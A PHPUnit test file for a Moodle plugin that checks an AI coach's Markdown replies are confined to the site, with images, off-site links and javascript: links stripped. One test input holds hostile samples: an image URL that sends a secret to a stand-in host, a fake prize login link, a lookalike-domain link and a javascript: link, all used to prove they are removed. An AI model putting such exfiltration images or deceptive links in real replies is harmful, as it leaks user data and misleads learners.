<?php
// This file is part of Moodle - https://moodle.org/
//
// Moodle is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// Moodle is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License
// along with Moodle.  If not, see <https://www.gnu.org/licenses/>.

namespace local_lmslabs_coach;

use local_lmslabs_coach\output\reply;

#[\PHPUnit\Framework\Attributes\CoversClass(\local_lmslabs_coach\output\reply::class)]
/**
 * Coach replies: no images or embeds, links only to this site.
 *
 * @package    local_lmslabs_coach
 * @category   test
 * @copyright  2026 LMS Labs <support@lmshostingservices.com>
 * @license    https://www.gnu.org/copyleft/gpl.html GNU GPL v3 or later
 * @covers     \local_lmslabs_coach\output\reply
 */
final class reply_test extends \advanced_testcase {
    public function test_hostile_reply_is_confined(): void {
        global $CFG;
        $this->resetAfterTest();
        $md = "Open [your quiz]({$CFG->wwwroot}/mod/quiz/view.php?id=3) next.\n\n" .
            "![x](https://evil.example/collect?d=secret) and [claim prize](https://evil.example/login) " .
            "and [tricky]({$CFG->wwwroot}.evil.example/x) and <a href=\"javascript:alert(1)\">js</a>.";
        $html = reply::html($md, \context_system::instance());
        $this->assertStringContainsString('href="' . $CFG->wwwroot . '/mod/quiz/view.php?id=3"', $html);
        $this->assertStringNotContainsString('evil.example', $html);
        $this->assertStringNotContainsString('<img', $html);
        $this->assertStringNotContainsString('javascript', $html);
        $this->assertStringContainsString('claim prize', $html, 'The words stay, only the link goes');
    }

    public function test_plain_text_is_unchanged(): void {
        $this->resetAfterTest();
        $html = reply::html("You're on **68%**, pass mark 70%.", \context_system::instance());
        $this->assertStringContainsString('<strong>68%</strong>', $html);
        $this->assertSame('', reply::confine(''));
    }
}
